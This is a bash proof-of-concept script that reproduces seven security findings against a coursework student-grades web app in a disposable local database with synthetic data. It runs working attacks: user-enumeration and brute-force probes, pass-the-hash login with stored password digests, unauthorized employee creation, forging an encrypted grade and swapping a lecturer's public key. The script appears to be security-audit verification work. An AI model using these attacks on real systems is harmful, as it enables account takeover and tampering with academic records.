#!/usr/bin/env bash
# Reproduces findings F1-F7 against the ORIGINAL coursework build (commit 9016f28)
# running locally against a disposable SQL Server container loaded with the
# baseline scripts and synthetic seed data. Never point this at a shared or real database.
#
# Required environment:
#   BASE_URL       baseline app, e.g. http://127.0.0.1:18081
#   DB_CONTAINER   docker container name of the disposable SQL Server
#   SA_PW_FILE     file holding that container's sa password (mode 600)
#   GRADES_JS      path to the baseline grades.js (git show 9016f28:src/main/resources/static/assets/js/grades.js)
set -euo pipefail

HERE="$(cd "$(dirname "$0")" && pwd)"
: "${BASE_URL:?}" "${DB_CONTAINER:?}" "${SA_PW_FILE:?}" "${GRADES_JS:?}"
WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT
LC() { node "$HERE/lab_crypto.mjs" "$@"; }
DBA() { # acts as a database administrator (sa) on the disposable container
  docker exec -e SQLCMDPASSWORD="$(cat "$SA_PW_FILE")" "$DB_CONTAINER" \
    /opt/mssql-tools18/bin/sqlcmd -S localhost -U sa -C -b -d QLSVNhom -h -1 -W -Q "SET NOCOUNT ON; $1"
}
DBA_LONG() { # same, without column truncation (for PEM values)
  docker exec -e SQLCMDPASSWORD="$(cat "$SA_PW_FILE")" "$DB_CONTAINER" \
    /opt/mssql-tools18/bin/sqlcmd -S localhost -U sa -C -b -d QLSVNhom -y 0 -Q "SET NOCOUNT ON; $1" | grep -- "-----BEGIN" | tr -d '\r' | sed -e 's/[[:space:]]*$//'
}
# Idempotent: remove synthetic rows left by a previous run.
DBA "DELETE FROM BANGDIEM WHERE MASV = N'SVX01'; DELETE FROM SINHVIEN WHERE MASV = N'SVX01'; DELETE FROM LOP WHERE MALOP = N'LX01'; DELETE FROM NHANVIEN WHERE MANV = N'NV900';" >/dev/null
login() { # $1 jar, $2 user, $3 sha1-hex
  curl -s -c "$1" -b "$1" -H 'Content-Type: application/json' \
    -d "{\"tendn\":\"$2\",\"matkhauHash\":\"$3\"}" -o "$WORK/login.json" -w '%{http_code}' "$BASE_URL/api/auth/login"
}
api() { # $1 jar, $2 method, $3 path, $4 body(optional)
  curl -s -b "$1" -c "$1" -X "$2" -H 'Content-Type: application/json' ${4:+-d "$4"} "$BASE_URL$3"
}
section() { printf '\n===== %s =====\n' "$1"; }

section "F3 anonymous /api/db-check (no session cookie)"
curl -s -w '\nHTTP %{http_code}\n' "$BASE_URL/api/db-check"

section "F2 login error for unknown user vs wrong password"
H_WRONG="$(LC sha1-utf16le 'definitely-wrong')"
printf 'unknown user  -> HTTP %s ' "$(login "$WORK/x.jar" nosuchuser "$H_WRONG")"; cat "$WORK/login.json"; echo
printf 'wrong password-> HTTP %s ' "$(login "$WORK/x.jar" andrewCarter "$H_WRONG")"; cat "$WORK/login.json"; echo

section "F4 25 consecutive failed logins, then the correct password"
codes=""
for _ in $(seq 1 25); do codes+="$(login "$WORK/x.jar" andrewCarter "$H_WRONG") "; done
echo "failed attempts: $codes"
printf 'correct password right after: HTTP %s\n' "$(login "$WORK/nv001.jar" andrewCarter "$(LC sha1-utf16le nv001pass)")"

section "F5 pass-the-hash: log in with the stored MATKHAU bytes, password unknown"
STORED="$(DBA "SELECT CONVERT(varchar(64), MATKHAU, 2) FROM NHANVIEN WHERE TENDN = N'bellaMorgan'")"
echo "DBA read stored digest (first 8 hex): ${STORED:0:8}..."
printf 'login as bellaMorgan with the digest only -> HTTP %s ' "$(login "$WORK/pth.jar" bellaMorgan "$STORED")"; cat "$WORK/login.json" | jq -c '{success,message,manv:.data.manv}'

section "F6 ordinary employee NV001 creates a new employee and lists all employees"
LC keygen "$WORK/victim"
VICTIM_PW="$(openssl rand -hex 12)"
SAL="$(LC encrypt "$WORK/victim/public.pem" 15000000)"
BODY="$(jq -nc --arg pub "$(cat "$WORK/victim/public.pem")" --arg mk "$(LC sha1-utf16le "$VICTIM_PW")" --arg l "$SAL" \
  '{manv:"NV900",hoten:"Synthetic Lecturer",email:"nv900@example.test",luongEncrypted:$l,tendn:"synthLecturer",mkHash:$mk,pub:$pub}')"
api "$WORK/nv001.jar" POST /api/employees "$BODY" | jq -c '{success,message}'
api "$WORK/nv001.jar" GET /api/employees | jq -c '[.data[] | {manv,tendn,pubkeyPrefix:(.pubkey[0:40])}]'

section "Setup: the legitimate lecturer NV900 records grade 4.5 for SVX01/HP001"
login "$WORK/victim.jar" synthLecturer "$(LC sha1-utf16le "$VICTIM_PW")" >/dev/null
api "$WORK/victim.jar" POST /api/classes '{"malop":"LX01","tenlop":"Synthetic class"}' | jq -c '{success,message}'
api "$WORK/victim.jar" POST /api/classes/LX01/students "{\"masv\":\"SVX01\",\"hoten\":\"Synthetic Student\",\"malop\":\"LX01\",\"tendn\":\"svx01\",\"matkhauHash\":\"$(LC sha1-utf16le "$(openssl rand -hex 8)")\"}" | jq -c '{success,message}'
LEGIT="$(LC encrypt "$WORK/victim/public.pem" '{"masv":"SVX01","mahp":"HP001","manv":"NV900","diemthi":"4.5"}')"
api "$WORK/victim.jar" POST /api/grades "$(jq -nc --arg c "$LEGIT" '{masv:"SVX01",mahp:"HP001",diemthiEncrypted:$c}')" | jq -c '{success}'

section "F1 DBA forges a grade using only the public key stored in the same database"
DBA_LONG "SELECT PUBKEY FROM NHANVIEN WHERE MANV = N'NV900'" > "$WORK/db_pub.pem"
FORGED="$(LC encrypt "$WORK/db_pub.pem" '{"masv":"SVX01","mahp":"HP001","manv":"NV900","diemthi":"10"}')"
DBA "UPDATE BANGDIEM SET DIEMTHI = 0x$(printf '%s' "$FORGED" | base64 -d | xxd -p | tr -d '\n') WHERE MASV = N'SVX01' AND MAHP = N'HP001'" >/dev/null
CT="$(api "$WORK/victim.jar" GET '/api/grades?masv=SVX01' | jq -r '.data[] | select(.mahp=="HP001") | .diemthiEncrypted')"
echo "lecturer's browser, with the lecturer's own private key, evaluates the stored row:"
LC browser-verify-grade "$GRADES_JS" "$WORK/victim/private.pem" "$CT" SVX01 HP001 NV900

section "F1 DBA substitutes the lecturer's public key (future grades encrypt to the attacker)"
LC keygen "$WORK/attacker"
echo "lecturer RSA spki sha256 prefix: $(LC fingerprint "$(cat "$WORK/victim/public.pem")")"
DBA "UPDATE NHANVIEN SET PUBKEY = '$(cat "$WORK/attacker/public.pem")' WHERE MANV = N'NV900'" >/dev/null
echo "spki served by /api/auth/me: $(LC fingerprint "$(api "$WORK/victim.jar" GET /api/auth/me | jq -r .data.pubkey)") (attacker spki: $(LC fingerprint "$(cat "$WORK/attacker/public.pem")"))"

section "F7 response headers for /login.html and /api/auth/me"
curl -s -D - -o /dev/null "$BASE_URL/login.html" | grep -iE '^(HTTP|content-security-policy|x-content-type-options|x-frame-options|referrer-policy|strict-transport-security)' || true
curl -s -D - -o /dev/null -b "$WORK/victim.jar" "$BASE_URL/api/auth/me" | grep -iE '^(HTTP|content-security-policy|x-content-type-options|x-frame-options|referrer-policy|set-cookie)' || true
echo "(only the lines above were present among CSP / nosniff / frame / referrer / HSTS headers)"
